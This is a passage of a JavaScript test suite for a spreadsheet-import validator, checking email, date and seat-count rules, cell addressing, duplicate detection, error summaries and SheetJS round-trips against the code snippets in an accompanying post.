      const details = [];
      if (g.rows.length > 1) details.push(`${g.rows.length} cells`);
      if (g.value !== "") {
        const example = g.rows.length > 1
          ? `${g.cell} is ${quoteValue(g.value)}`
          : quoteValue(g.value);
        details.push(g.note ? `${example}, ${g.note}` : example);
      }
      const extra = details.length ? ` (${details.join("; ")})` : "";
      return `${g.label} ${g.message}: ${where}${extra}`;
    });
}

const errExample = () => {
// The rows your CSV or Excel parser returned, one array per row, blank rows kept.
const rows = [
  ["Name", "Email", "Signup date", "Seats"],
  ["Yui Tanaka", "yui@example.jp", "2026-01-05", "3"],
  ["Ken Mori", "ken@example", "2026-02-31", "2"],
  ["", "ana@example.com", "2026-03-01", "0"],
  ["Ana Silva", "Ana@Example.com", "31/03/2026", "1.5"],
  [],
  ["Lee Chen", "lee@example.com", "", ""],
  ["Bo Berg", "bo@example.com", "2026-13-01", "12000"],
];
// From your column mapping step: the field "email" is in index 1 of each row.
const columns = { name: 0, email: 1, signupDate: 2, seats: 3 };

const result = validateRows(rows, 0, columns, FIELDS);
const lines = [...result.fileErrors, ...summarizeErrors(result.errors)];
if (result.moreErrors) {
  const n = result.moreErrors;
  lines.push(`${n} more ${n === 1 ? "problem was" : "problems were"} found but not listed.`);
}
// result.valid: [{ rowNumber: 2, data: {...} }, { rowNumber: 7, data: {...} }]
// Show `lines` as plain text (for example with textContent): they contain
// text from the user's file.
  return { rows, columns, result, lines };
};
const ERR_LINES = "Email is not an email address: B3 (\"ken@example\")\nSignup date is not a real date: C3, C8 (2 cells; C3 is \"2026-02-31\")\nName is empty: A4\nSeats must be between 1 and 10,000: D4, D8 (2 cells; D4 is \"0\")\nEmail is a duplicate: B5 (\"Ana@Example.com\", first seen in B4)\nSignup date is not a date in the form YYYY-MM-DD: C5 (\"31/03/2026\")\nSeats is not a whole number: D5 (\"1.5\")".split("\n");

ok("err: checks accept good values and reject bad ones", () => {
  assert.strictEqual(new Date(Date.UTC(2026, 1, 31)).toISOString().slice(0, 10), "2026-03-03"); // why isDate compares back
  assert.deepStrictEqual(isEmail("Yui@Example.jp"), { value: "Yui@Example.jp", key: "yui@example.jp" });
  for (const bad of ["ken@example", "yui example.jp", "@example.com", "a b@example.com", "yui@", ""]) assert.deepStrictEqual(isEmail(bad), { error: "is not an email address" }, bad);
  assert.deepStrictEqual(isEmail("a@b..c"), { value: "a@b..c", key: "a@b..c" }); // a shape check only
  assert.strictEqual(isEmail("\u200bken@example.com".trim()).value, "\u200bken@example.com"); // trim() keeps U+200B
  assert.strictEqual("\u00a0ken@example.com ".trim(), "ken@example.com"); // but removes no-break spaces
  assert.deepStrictEqual(isDate("2024-02-29"), { value: "2024-02-29" });
  assert.strictEqual(new Date(Date.UTC(1, 0, 1)).getUTCFullYear(), 1901); // why isDate uses setUTCFullYear
  for (const y of ["0001-01-01", "0099-12-31", "0004-02-29", "9999-12-31"]) assert.deepStrictEqual(isDate(y), { value: y }, y);
  assert.deepStrictEqual(isDate("0001-02-29"), { error: "is not a real date" });
  for (const bad of ["2026-02-29", "2026-02-31", "2026-13-01", "2026-00-10", "2026-04-31"]) assert.deepStrictEqual(isDate(bad), { error: "is not a real date" }, bad);
  for (const bad of ["31/03/2026", "2026-1-01", "2026-01-05 10:00", "2026-01-05T13:30:00", "20260105", "5 Jan 2026", "46027"]) assert.deepStrictEqual(isDate(bad), { error: "is not a date in the form YYYY-MM-DD" }, bad);
  const seats = isWholeNumber(1, 10000);
  assert.deepStrictEqual(seats("3"), { value: 3 });
  assert.deepStrictEqual(seats("10000"), { value: 10000 });
  assert.deepStrictEqual(seats("1"), { value: 1 });
  assert.deepStrictEqual(seats("0"), { error: "must be between 1 and 10,000" });
  assert.deepStrictEqual(seats("-3"), { error: "must be between 1 and 10,000" });
  assert.deepStrictEqual(seats("10001"), { error: "must be between 1 and 10,000" });
  assert.deepStrictEqual(seats("99999999999999999999"), { error: "is too large" });
  assert.deepStrictEqual(isWholeNumber(-Infinity, Infinity)("9007199254740991"), { value: 9007199254740991 });
  assert.deepStrictEqual(isWholeNumber(-Infinity, Infinity)("9007199254740993"), { error: "is too large" });
  assert.deepStrictEqual(isWholeNumber(-Infinity, Infinity)("-99999999999999999999"), { error: "is too small" });
  for (const bad of ["1.5", "1,000", "1e3", "three", "3 seats", "+3", String(0.1 * 3 * 10 - 1)]) assert.deepStrictEqual(seats(bad), { error: "is not a whole number" }, bad);
});
ok("err: columnLetter", () => {
  assert.deepStrictEqual([0, 25, 26, 27, 51, 52, 701, 702, 16383].map(columnLetter), ["A", "Z", "AA", "AB", "AZ", "BA", "ZZ", "AAA", "XFD"]);
});
ok("err: the example gives the lines shown in the post", () => {
  const { result, lines } = errExample();
  assert.deepStrictEqual(lines, ERR_LINES);
  assert.deepStrictEqual(result.fileErrors, []);
  assert.deepStrictEqual(result.errors.map((e) => e.cell), ["B3", "C3", "A4", "D4", "B5", "C5", "D5", "C8", "D8"]);
  assert.deepStrictEqual(result.badRows, [3, 4, 5, 8]);
  assert.deepStrictEqual(result.valid, [
    { rowNumber: 2, data: { name: "Yui Tanaka", email: "yui@example.jp", signupDate: "2026-01-05", seats: 3 } },
    { rowNumber: 7, data: { name: "Lee Chen", email: "lee@example.com", signupDate: null, seats: null } },
  ]);
  // The grid snippet gives what its comments say.
  const cellsFn = new Function("result", "// For a grid: the messages for each cell, by address. Mark these cells.\n// Errors past maxErrors are not here: raise it if every bad cell must show.\nconst messagesByCell = new Map();\nfor (const e of result.errors) {\n  const text = `${e.label} ${e.message}${e.note ? ` (${e.note})` : \"\"}`;\n  messagesByCell.set(e.cell, [...(messagesByCell.get(e.cell) ?? []), text]);\n}\nmessagesByCell.get(\"B5\"); // ['Email is a duplicate (first seen in B4)']\nmessagesByCell.has(\"A2\"); // false".replace(/\nmessagesByCell\.get[^\n]*\nmessagesByCell\.has[^\n]*$/, "") + "\nreturn messagesByCell;");
  const byCell = cellsFn(result);
  assert.deepStrictEqual(byCell.get("B5"), ["Email is a duplicate (first seen in B4)"]);
  assert.strictEqual(byCell.has("A2"), false);
  assert("// For a grid: the messages for each cell, by address. Mark these cells.\n// Errors past maxErrors are not here: raise it if every bad cell must show.\nconst messagesByCell = new Map();\nfor (const e of result.errors) {\n  const text = `${e.label} ${e.message}${e.note ? ` (${e.note})` : \"\"}`;\n  messagesByCell.set(e.cell, [...(messagesByCell.get(e.cell) ?? []), text]);\n}\nmessagesByCell.get(\"B5\"); // ['Email is a duplicate (first seen in B4)']\nmessagesByCell.has(\"A2\"); // false".includes(`messagesByCell.get("B5"); // ['Email is a duplicate (first seen in B4)']`));
  assert.strictEqual(byCell.size, 9);
  const twoMsgs = cellsFn({ errors: [{ cell: "C3", label: "End", message: "is before Start" }, { cell: "C3", label: "End", message: "is in the future" }] });
  assert.deepStrictEqual(twoMsgs.get("C3"), ["End is before Start", "End is in the future"]);
  assert.deepStrictEqual(result.errors[4], { cell: "B5", rowNumber: 5, columnIndex: 1, label: "Email", value: "Ana@Example.com", message: "is a duplicate", note: "first seen in B4" });
  assert.deepStrictEqual(result.errors[0], { cell: "B3", rowNumber: 3, columnIndex: 1, label: "Email", value: "ken@example", message: "is not an email address", note: undefined });
  assert.strictEqual(result.moreErrors, 0);
});
ok("err: addresses follow the sheet, not the array", () => {
  const { rows, columns } = errExample();
  // The same table stored from B3: rows[0][0] is cell B3.
  const r = validateRows(rows, 0, columns, FIELDS, { origin: { row: 2, col: 1 } });
  assert.deepStrictEqual(r.errors.slice(0, 3).map((e) => e.cell), ["C5", "D5", "B6"]);
  assert.deepStrictEqual(r.valid.map((v) => v.rowNumber), [4, 9]);
  assert.deepStrictEqual(summarizeErrors(r.errors)[0], 'Email is not an email address: C5 ("ken@example")');
  // A title and a blank line above the header: header index 2, data from row 4.
  const titled = [["Customer export"], [], ...rows.slice(0, 3)];
  assert.deepStrictEqual(validateRows(titled, 2, columns, FIELDS).errors.map((e) => e.cell), ["B5", "C5"]);
  // Columns in another order, with an unmapped column in between that is never checked.
  const moved = [["Seats", "Notes", "Email", "Name"], ["0", "<b>vip</b>", "x", "Yui"]];
  const m = validateRows(moved, 0, { seats: 0, email: 2, name: 3 }, FIELDS);
  assert.deepStrictEqual(m.errors.map((e) => e.cell), ["C2", "A2"]);
  // A row is blank when its mapped columns are empty, even if another column has text.
  const notes = [["Name", "Email", "Notes"], ["", "", "call back"], ["Yui", "yui@example.jp", ""]];
  const n = validateRows(notes, 0, { name: 0, email: 1 }, FIELDS);
  assert.deepStrictEqual([n.errors, n.valid.map((v) => v.rowNumber)], [[], [3]]);
});
ok("err: file-level errors stop row checks", () => {
  const { rows } = errExample();
  const r = validateRows(rows, 0, { name: 0, seats: 3 }, FIELDS);
  assert.deepStrictEqual(r.fileErrors, ['No column for the required field "Email".']);
  assert.deepStrictEqual([r.errors.length, r.valid.length, r.badRows.length], [0, 0, 0]);
  const none = validateRows(rows, 0, {}, FIELDS);
  assert.deepStrictEqual(none.fileErrors, ['No column for the required field "Name".', 'No column for the required field "Email".']);
  const empty = validateRows([rows[0], [], ["", " ", null]], 0, { name: 0, email: 1, signupDate: 2, seats: 3 }, FIELDS);
  assert.deepStrictEqual(empty.fileErrors, ["The file has no data rows."]);
  assert.deepStrictEqual(validateRows([rows[0]], 0, { name: 0, email: 1 }, FIELDS).fileErrors, ["The file has no data rows."]);
  assert.deepStrictEqual(validateRows([], 0, { name: 0, email: 1 }, FIELDS).fileErrors, ["The file has no data rows."]);
  // Optional fields may be left unmapped: they are not in data at all.
  const r2 = validateRows([["Name", "Email"], ["Yui", "yui@example.jp"]], 0, { name: 0, email: 1 }, FIELDS);
  assert.deepStrictEqual(r2.valid, [{ rowNumber: 2, data: { name: "Yui", email: "yui@example.jp" } }]);
  // The imported email keeps its case; only the duplicate check ignores it.
  const kept = validateRows([["Name", "Email"], ["Yui", "Yui@Example.jp"]], 0, { name: 0, email: 1 }, FIELDS);
  assert.strictEqual(kept.valid[0].data.email, "Yui@Example.jp");
});
ok("err: spaces, numbers, short rows and missing cells", () => {
  const head = ["Name", "Email", "Signup date", "Seats"];
  const cols = { name: 0, email: 1, signupDate: 2, seats: 3 };
  const r = validateRows([head,
    ["  Yui  ", "\u00a0yui@example.jp ", "2026-01-05", 3],
    ["Ken", "ken@example.com", 46027, 2.5],
    ["", "", "", "4"],
    [null, undefined],
    ["Bo"],
    ["Ana", "ana@example.com", "2026-03-01", 1e21]], 0, cols, FIELDS);
  assert.deepStrictEqual(r.valid, [{ rowNumber: 2, data: { name: "Yui", email: "yui@example.jp", signupDate: "2026-01-05", seats: 3 } }]);
  assert.deepStrictEqual(r.errors.map((e) => `${e.cell} ${e.message}`), [
    "C3 is not a date in the form YYYY-MM-DD", "D3 is not a whole number",
    "A4 is empty", "B4 is empty", "B6 is empty", "D7 is not a whole number"]);
  assert.strictEqual(r.errors[0].value, "46027"); // an Excel date serial number, as text
  // Floats, very large numbers and Date objects become text that the checks reject.
  const odd = validateRows([head, ["Al", "al@x.io", new Date(Date.UTC(2026, 0, 5)), 0.1 + 0.2], ["Bo", "bo@x.io", "", 1e21]], 0, cols, FIELDS);
  assert.deepStrictEqual(odd.errors.map((e) => `${e.cell} ${e.message}`), ["C2 is not a date in the form YYYY-MM-DD", "D2 is not a whole number", "D3 is not a whole number"]);
  assert.deepStrictEqual([odd.errors[1].value, odd.errors[2].value], ["0.30000000000000004", "1e+21"]);
  assert.deepStrictEqual(r.badRows, [3, 4, 6, 7]); // row 5 is blank
});
ok("err: duplicates, and the error limit", () => {
  const rows = [["Name", "Email"], ...Array.from({ length: 6 }, (_, i) => [`P${i}`, i % 2 ? "Same@example.com" : "same@example.com"])];
  const r = validateRows(rows, 0, { name: 0, email: 1 }, FIELDS, { maxErrors: 3 });
  assert.deepStrictEqual(r.errors.map((e) => `${e.cell} ${e.message} ${e.note}`), ["B3 is a duplicate first seen in B2", "B4 is a duplicate first seen in B2", "B5 is a duplicate first seen in B2"]);
  assert.strictEqual(r.moreErrors, 2);
  assert.deepStrictEqual(r.badRows, [3, 4, 5, 6, 7]); // rows past the limit are still bad
  assert.deepStrictEqual(summarizeErrors(r.errors), ['Email is a duplicate: B3:B5 (3 cells; B3 is "Same@example.com", first seen in B2)']);
  // The first occurrence counts even if its row has another error.
  const firstBad = validateRows([["Name", "Email"], ["", "a@x.io"], ["B", "a@x.io"]], 0, { name: 0, email: 1 }, FIELDS);
  assert.deepStrictEqual(firstBad.errors.map((e) => `${e.cell} ${e.message}`), ["A2 is empty", "B3 is a duplicate"]);
  assert.deepStrictEqual(firstBad.valid, []);
  // A zero-width space at the start survives trim(), so the duplicate is missed.
  // A blank row between two bad rows splits the range.
  const gap = validateRows([["Name", "Email"], ["A", "x"], [], ["B", "y"]], 0, { name: 0, email: 1 }, FIELDS);
  assert.deepStrictEqual(summarizeErrors(gap.errors), ['Email is not an email address: B2, B4 (2 cells; B2 is "x")']);
  const zw = validateRows([["Name", "Email"], ["A", "ken@example.com"], ["B", "\u200bken@example.com"]], 0, { name: 0, email: 1 }, FIELDS);
  assert.deepStrictEqual([zw.errors.length, zw.valid.length], [0, 2]);
  // An invalid value is not remembered as seen.
  const invalid = validateRows([["Name", "Email"], ["A", "bad"], ["B", "bad"]], 0, { name: 0, email: 1 }, FIELDS);
  assert.deepStrictEqual(invalid.errors.map((e) => e.message), ["is not an email address", "is not an email address"]);
  // The limit line in the example: one and several.
  const many = [["Name", "Email"], ...Array.from({ length: 1003 }, (_, i) => [`P${i}`, "x"])];
  const big = validateRows(many, 0, { name: 0, email: 1 }, FIELDS);
  assert.deepStrictEqual([big.errors.length, big.moreErrors], [1000, 3]);
  assert.deepStrictEqual(summarizeErrors(big.errors), ['Email is not an email address: B2:B1001 (1000 cells; B2 is "x")']);
  const src = "// The rows your CSV or Excel parser returned, one array per row, blank rows kept.\nconst rows = [\n  [\"Name\", \"Email\", \"Signup date\", \"Seats\"],\n  [\"Yui Tanaka\", \"yui@example.jp\", \"2026-01-05\", \"3\"],\n  [\"Ken Mori\", \"ken@example\", \"2026-02-31\", \"2\"],\n  [\"\", \"ana@example.com\", \"2026-03-01\", \"0\"],\n  [\"Ana Silva\", \"Ana@Example.com\", \"31/03/2026\", \"1.5\"],\n  [],\n  [\"Lee Chen\", \"lee@example.com\", \"\", \"\"],\n  [\"Bo Berg\", \"bo@example.com\", \"2026-13-01\", \"12000\"],\n];\n// From your column mapping step: the field \"email\" is in index 1 of each row.\nconst columns = { name: 0, email: 1, signupDate: 2, seats: 3 };\n\nconst result = validateRows(rows, 0, columns, FIELDS);\nconst lines = [...result.fileErrors, ...summarizeErrors(result.errors)];\nif (result.moreErrors) {\n  const n = result.moreErrors;\n  lines.push(`${n} more ${n === 1 ? \"problem was\" : \"problems were\"} found but not listed.`);\n}\n// result.valid: [{ rowNumber: 2, data: {...} }, { rowNumber: 7, data: {...} }]\n// Show `lines` as plain text (for example with textContent): they contain\n// text from the user's file.";
  const limitLine = (n) => new Function("n", "return `${n} more ${n === 1 ? \"problem was\" : \"problems were\"} found but not listed.`;")(n);
  assert(src.includes('${n} more ${n === 1 ? "problem was" : "problems were"} found but not listed.'));
  assert.deepStrictEqual([limitLine(1), limitLine(3)], ["1 more problem was found but not listed.", "3 more problems were found but not listed."]);
});
ok("err: summary ranges, limits and quoting", () => {
  assert.deepStrictEqual(rowRanges([14, 15, 16, 20, 22, 23]), [{ from: 14, to: 16 }, { from: 20, to: 20 }, { from: 22, to: 23 }]);
  assert.deepStrictEqual(rowRanges([2, 2, 3]), [{ from: 2, to: 3 }]);
  const many = [2, 3, 5, 7, 9, 11, 12].map((row) => ({ cell: "AB" + row, columnIndex: 27, rowNumber: row, label: "Seats", value: "x", message: "is not a whole number" }));
  assert.deepStrictEqual(summarizeErrors(many), ['Seats is not a whole number: AB2:AB3, AB5, AB7, AB9 and 2 more cells (7 cells; AB2 is "x")']);
  assert.deepStrictEqual(summarizeErrors(many, { maxRanges: 10 }), ['Seats is not a whole number: AB2:AB3, AB5, AB7, AB9, AB11:AB12 (7 cells; AB2 is "x")']);
  assert.deepStrictEqual(summarizeErrors([]), []);
  assert.strictEqual(quoteValue('say "hi"\nnow'), '"say \\"hi\\"\\nnow"');
  assert.strictEqual(quoteValue("x".repeat(40)), JSON.stringify("x".repeat(40)));
  assert.strictEqual(quoteValue("x".repeat(45)), JSON.stringify("x".repeat(39) + "\u2026"));
  assert.strictEqual(quoteValue("\u{1F600}".repeat(41)), JSON.stringify("\u{1F600}".repeat(39) + "\u2026"));
  const family = "\u{1F468}\u200d\u{1F469}\u200d\u{1F467}";
  assert.strictEqual(quoteValue("x".repeat(38) + family + "yz"), JSON.stringify("x".repeat(38) + family + "\u2026"));
  // Errors added out of order are sorted first.
  const late = [9, 3, 4].map((row) => ({ cell: "C" + row, columnIndex: 2, rowNumber: row, label: "End", value: String(row), message: "is before Start" }));
  assert.deepStrictEqual(summarizeErrors(late), ['End is before Start: C3:C4, C9 (3 cells; C3 is "3")']);
  // The same cell reported twice with the same message counts once.
  const twice = [3, 3, 4].map((row) => ({ cell: "C" + row, columnIndex: 2, rowNumber: row, label: "End", value: "x", message: "is before Start" }));
  assert.deepStrictEqual(summarizeErrors(twice), ['End is before Start: C3:C4 (2 cells; C3 is "x")']);
  assert.deepStrictEqual(summarizeErrors(twice.slice(0, 2)), ['End is before Start: C3 ("x")']);
  // ...but with another message it gets its own line.
  const other = [{ cell: "C3", columnIndex: 2, rowNumber: 3, label: "End", value: "x", message: "is before Start" }, { cell: "C3", columnIndex: 2, rowNumber: 3, label: "End", value: "x", message: "is in the future" }];
  assert.strictEqual(summarizeErrors(other).length, 2);
  // Duplicates of different first cells share one line; only the example's note is shown.
  const dups = [["Name", "Email"], ["A", "a@x.io"], ["B", "b@x.io"], ["C", "a@x.io"], ["D", "b@x.io"]];
  const dupErrors = validateRows(dups, 0, { name: 0, email: 1 }, FIELDS).errors;
  assert.deepStrictEqual(dupErrors.map((e) => e.note), ["first seen in B2", "first seen in B3"]);
  assert.deepStrictEqual(summarizeErrors(dupErrors), ['Email is a duplicate: B4:B5 (2 cells; B4 is "a@x.io", first seen in B2)']);
  // Same problem in two columns: two lines, ordered by first row, then by column. Empty cells have no example.
  const two = [
    { cell: "D2", columnIndex: 3, rowNumber: 2, label: "Seats", value: "", message: "is empty" },
    { cell: "A2", columnIndex: 0, rowNumber: 2, label: "Name", value: "", message: "is empty" },
    { cell: "A9", columnIndex: 0, rowNumber: 9, label: "Name", value: "", message: "is empty" },
  ];
  assert.deepStrictEqual(summarizeErrors(two), ["Name is empty: A2, A9 (2 cells)", "Seats is empty: D2"]);
});
ok("err: leading zeros and range messages", () => {
  assert.deepStrictEqual(isWholeNumber(1, 10000)("007"), { value: 7 });
  assert.deepStrictEqual(isWholeNumber(1, 10000)("1,000"), { error: "is not a whole number" });
  assert.deepStrictEqual(isWholeNumber(1, Infinity)("0"), { error: "must be between 1 and \u221e" });
});
ok("err: SheetJS rows and origin keep sheet addresses, blank rows included", () => {
  const { rows: exampleRows, columns } = errExample();
  // The example table placed at B3 in a saved .xlsx; its blank row (sheet row 8) has no cells at all.
  const roundTrip = (ws) => {
    const wb = XLSX.utils.book_new();
    XLSX.utils.book_append_sheet(wb, ws, "S");
    const back = XLSX.read(XLSX.write(wb, { type: "buffer", bookType: "xlsx" }), { type: "buffer" });
    return back.Sheets.S;
  };
  const built = XLSX.utils.aoa_to_sheet(exampleRows.slice(0, 5), { origin: "B3" });
  XLSX.utils.sheet_add_aoa(built, exampleRows.slice(6), { origin: "B9" });
  built["!ref"] = "B3:E10"; // as Excel saves it: the used range, not from A1
  const sheet = roundTrip(built);
  const run = new Function("XLSX", "sheet", "columns", "FIELDS", "validateRows", "// With SheetJS: rows and origin from one worksheet.\nconst range = XLSX.utils.decode_range(sheet[\"!ref\"]);\nconst rows = XLSX.utils.sheet_to_json(sheet, { header: 1, blankrows: true });\nconst origin = { row: range.s.r, col: range.s.c }; // B3 -> { row: 2, col: 1 }\nconst result = validateRows(rows, 0, columns, FIELDS, { origin });" + "\nreturn { rows, origin, result };");
  const { rows, origin, result } = run(XLSX, sheet, columns, FIELDS, validateRows);
  assert.deepStrictEqual(origin, { row: 2, col: 1 });
  assert.strictEqual(rows.length, exampleRows.length);
  assert.deepStrictEqual(result.errors.slice(0, 3).map((e) => e.cell), ["C5", "D5", "B6"]);
  assert.deepStrictEqual(result.valid.map((v) => v.rowNumber), [4, 9]);
  // A sheet with an empty row 3: blankrows: true keeps it, blankrows: false makes the addresses drift.
  const gapBuilt = XLSX.utils.aoa_to_sheet([["Name", "Email"], ["A", "x"]]);
  XLSX.utils.sheet_add_aoa(gapBuilt, [["B", "y"]], { origin: "A4" });
  const gap = roundTrip(gapBuilt);
  const g = run(XLSX, gap, { name: 0, email: 1 }, FIELDS, validateRows);
  assert.deepStrictEqual(g.result.errors.map((e) => e.cell), ["B2", "B4"]);
  const dropped = XLSX.utils.sheet_to_json(gap, { header: 1, blankrows: false });
  assert.deepStrictEqual(validateRows(dropped, 0, { name: 0, email: 1 }, FIELDS).errors.map((e) => e.cell), ["B2", "B3"]); // drifted
});
ok("err: quoteValue falls back to code points without Intl.Segmenter", () => {
  const src = "// Rows [14, 15, 16, 20] -> [{ from: 14, to: 16 }, { from: 20, to: 20 }]\nfunction rowRanges(rowNumbers) {\n  const ranges = [];\n  for (const n of rowNumbers) {\n    const last = ranges[ranges.length - 1];\n    if (last && n <= last.to) continue; // the same row twice\n    if (last && n === last.to + 1) last.to = n;\n    else ranges.push({ from: n, to: n });\n  }\n  return ranges;\n}\n\n// A cell value in quotes, with quotes and line breaks escaped, cut at max\n// characters. Counting graphemes (what a reader sees as one character)\n// means an emoji is never cut in half.\n// Without Intl.Segmenter, it falls back to code points.\nconst graphemes = typeof Intl.Segmenter === \"function\"\n  ? new Intl.Segmenter(undefined, { granularity: \"grapheme\" }) : null;\nfunction quoteValue(text, max = 40) {\n  const chars = graphemes\n    ? Array.from(graphemes.segment(text), (part) => part.segment)\n    : Array.from(text);\n  const short = chars.length > max ? chars.slice(0, max - 1).join(\"\") + \"\u2026\" : text;\n  return JSON.stringify(short);\n}\n\n// One line per column and message, ordered by the first cell of each line\n// (top to bottom, then left to right), so the list reads like the sheet:\n// 'Signup date is not a real date: C3, C8 (2 cells; C3 is \"2026-02-31\")'\nfunction summarizeErrors(errors, { maxRanges = 4 } = {}) {\n  const groups = new Map();\n  // Errors you add yourself may come in any order, so sort a copy first.\n  const sorted = [...errors]\n    .sort((a, b) => a.rowNumber - b.rowNumber || a.columnIndex - b.columnIndex);\n  for (const e of sorted) {\n    const key = `${e.columnIndex} ${e.message}`;\n    // A group keeps its first error's fields: that cell is the example.\n    if (!groups.has(key)) groups.set(key, { ...e, rows: [] });\n    const rows = groups.get(key).rows;\n    // A cell reported twice with the same message counts once.\n    if (rows[rows.length - 1] !== e.rowNumber) rows.push(e.rowNumber);\n  }\n  return [...groups.values()]\n    .sort((a, b) => a.rowNumber - b.rowNumber || a.columnIndex - b.columnIndex)\n    .map((g) => {\n      const letter = columnLetter(g.columnIndex);\n      const ranges = rowRanges(g.rows);\n      const shown = ranges.slice(0, maxRanges);\n      const address = ({ from, to }) =>\n        from === to ? `${letter}${from}` : `${letter}${from}:${letter}${to}`;\n      let where = shown.map(address).join(\", \");\n      const listed = shown.reduce((sum, { from, to }) => sum + to - from + 1, 0);\n      if (g.rows.length > listed) where += ` and ${g.rows.length - listed} more cells`;\n      const details = [];\n      if (g.rows.length > 1) details.push(`${g.rows.length} cells`);\n      if (g.value !== \"\") {\n        const example = g.rows.length > 1\n          ? `${g.cell} is ${quoteValue(g.value)}`\n          : quoteValue(g.value);\n        details.push(g.note ? `${example}, ${g.note}` : example);\n      }\n      const extra = details.length ? ` (${details.join(\"; \")})` : \"\";\n      return `${g.label} ${g.message}: ${where}${extra}`;\n    });\n}";
  const fallback = new Function("Intl", "columnLetter", src + "\nreturn quoteValue;")({}, columnLetter);
  assert.strictEqual(fallback("x".repeat(45)), JSON.stringify("x".repeat(39) + "\u2026"));
  assert.strictEqual(fallback("\u{1F600}".repeat(41)), JSON.stringify("\u{1F600}".repeat(39) + "\u2026"));
  assert.strictEqual(fallback("short"), '"short"');
});
ok("err: snippets have no invisible characters", () => {
  for (const s of ["// Each check gets the trimmed text of one cell and returns { value } or\n// { error }. The error completes a sentence that starts with the field's label.\n// isEmail also returns a key: the lowercase address that unique fields compare.\nconst isEmail = (text) =>\n  /^[^\\s@]+@[^\\s@]+\\.[^\\s@]+$/.test(text)\n    ? { value: text, key: text.toLowerCase() }\n    : { error: \"is not an email address\" };\n\nconst isDate = (text) => {\n  const m = /^(\\d{4})-(\\d{2})-(\\d{2})$/.exec(text);\n  if (!m) return { error: \"is not a date in the form YYYY-MM-DD\" };\n  const [year, month, day] = [Number(m[1]), Number(m[2]), Number(m[3])];\n  // setUTCFullYear, unlike Date.UTC, keeps years 0-99 as written.\n  const date = new Date(0);\n  date.setUTCFullYear(year, month - 1, day);\n  // It turns 2026-02-31 into March 3, so compare the parts back.\n  const same = date.getUTCFullYear() === year\n    && date.getUTCMonth() === month - 1\n    && date.getUTCDate() === day;\n  return same ? { value: text } : { error: \"is not a real date\" };\n};\n\nconst isWholeNumber = (min, max) => (text) => {\n  if (!/^-?\\d+$/.test(text)) return { error: \"is not a whole number\" };\n  const n = Number(text);\n  if (!Number.isSafeInteger(n)) return { error: n > 0 ? \"is too large\" : \"is too small\" };\n  if (n < min || n > max) {\n    const [low, high] = [min, max].map((x) => x.toLocaleString(\"en-US\"));\n    return { error: `must be between ${low} and ${high}` };\n  }\n  return { value: n };\n};\n\nconst FIELDS = [\n  { key: \"name\", label: \"Name\", required: true, check: (text) => ({ value: text }) },\n  { key: \"email\", label: \"Email\", required: true, unique: true, check: isEmail },\n  { key: \"signupDate\", label: \"Signup date\", check: isDate },\n  { key: \"seats\", label: \"Seats\", check: isWholeNumber(1, 10000) },\n];", "// 0 -> \"A\", 25 -> \"Z\", 26 -> \"AA\"\nconst columnLetter = (i) =>\n  (i >= 26 ? columnLetter(Math.floor(i / 26) - 1) : \"\")\n  + String.fromCharCode(65 + (i % 26));\n\n// rows: arrays of cell values from your parser (strings, numbers or empty).\n// headerIndex: which entry of rows is the header.\n// columns: { fieldKey: index in each row }, from your column mapping step.\n// Leave unmapped fields out (not -1 or null).\n// origin: the sheet cell of rows[0][0], 0-based; A1 is { row: 0, col: 0 }.\nfunction validateRows(rows, headerIndex, columns, fields, options = {}) {\n  const { origin = { row: 0, col: 0 }, maxErrors = 1000 } = options;\n  const result = {\n    fileErrors: [], errors: [], moreErrors: 0, valid: [], badRows: [] };\n  for (const field of fields) {\n    if (field.required && columns[field.key] === undefined) {\n      result.fileErrors.push(`No column for the required field \"${field.label}\".`);\n    }\n  }\n  if (result.fileErrors.length) return result;\n\n  const mapped = fields.filter((f) => columns[f.key] !== undefined);\n  // For each unique field: converted value -> the cell where it was first seen.\n  const seen = new Map(\n    mapped.filter((f) => f.unique).map((f) => [f.key, new Map()]));\n  for (let i = headerIndex + 1; i < rows.length; i++) {\n    const row = rows[i] ?? [];\n    const texts = mapped.map((f) => String(row[columns[f.key]] ?? \"\").trim());\n    // A row is blank when its mapped cells are empty; other columns are ignored.\n    if (texts.every((t) => t === \"\")) continue;\n\n    const rowNumber = origin.row + i + 1; // the number a spreadsheet app shows\n    const data = {};\n    let rowHasError = false;\n    mapped.forEach((field, f) => {\n      const column = origin.col + columns[field.key];\n      const cell = columnLetter(column) + rowNumber;\n      const text = texts[f];\n      const report = (message, note) => {\n        rowHasError = true;\n        // Past maxErrors, errors are only counted, so the list stays small.\n        if (result.errors.length < maxErrors) {\n          result.errors.push({ cell, rowNumber, columnIndex: column, label: field.label,\n            value: text, message, note });\n        } else {\n          result.moreErrors++;\n        }\n      };\n      if (text === \"\") {\n        if (field.required) report(\"is empty\");\n        else data[field.key] = null;\n        return;\n      }\n      const checked = field.check(text);\n      if (\"error\" in checked) {\n        report(checked.error);\n        return;\n      }\n      const earlier = seen.get(field.key);\n      if (earlier) {\n        // The first occurrence counts even if its own row has another error.\n        const key = String(checked.key ?? checked.value);\n        if (earlier.has(key)) {\n          report(\"is a duplicate\", `first seen in ${earlier.get(key)}`);\n          return;\n        }\n        earlier.set(key, cell);\n      }\n      data[field.key] = checked.value;\n    });\n    if (rowHasError) result.badRows.push(rowNumber);\n    else result.valid.push({ rowNumber, data });\n  }\n  if (!result.valid.length && !result.badRows.length) {\n    result.fileErrors.push(\"The file has no data rows.\");\n  }\n  return result;\n}", "// Rows [14, 15, 16, 20] -> [{ from: 14, to: 16 }, { from: 20, to: 20 }]\nfunction rowRanges(rowNumbers) {\n  const ranges = [];\n  for (const n of rowNumbers) {\n    const last = ranges[ranges.length - 1];\n    if (last && n <= last.to) continue; // the same row twice\n    if (last && n === last.to + 1) last.to = n;\n    else ranges.push({ from: n, to: n });\n  }\n  return ranges;\n}\n\n// A cell value in quotes, with quotes and line breaks escaped, cut at max\n// characters. Counting graphemes (what a reader sees as one character)\n// means an emoji is never cut in half.\n// Without Intl.Segmenter, it falls back to code points.\nconst graphemes = typeof Intl.Segmenter === \"function\"\n  ? new Intl.Segmenter(undefined, { granularity: \"grapheme\" }) : null;\nfunction quoteValue(text, max = 40) {\n  const chars = graphemes\n    ? Array.from(graphemes.segment(text), (part) => part.segment)\n    : Array.from(text);\n  const short = chars.length > max ? chars.slice(0, max - 1).join(\"\") + \"\u2026\" : text;\n  return JSON.stringify(short);\n}\n\n// One line per column and message, ordered by the first cell of each line\n// (top to bottom, then left to right), so the list reads like the sheet:\n// 'Signup date is not a real date: C3, C8 (2 cells; C3 is \"2026-02-31\")'\nfunction summarizeErrors(errors, { maxRanges = 4 } 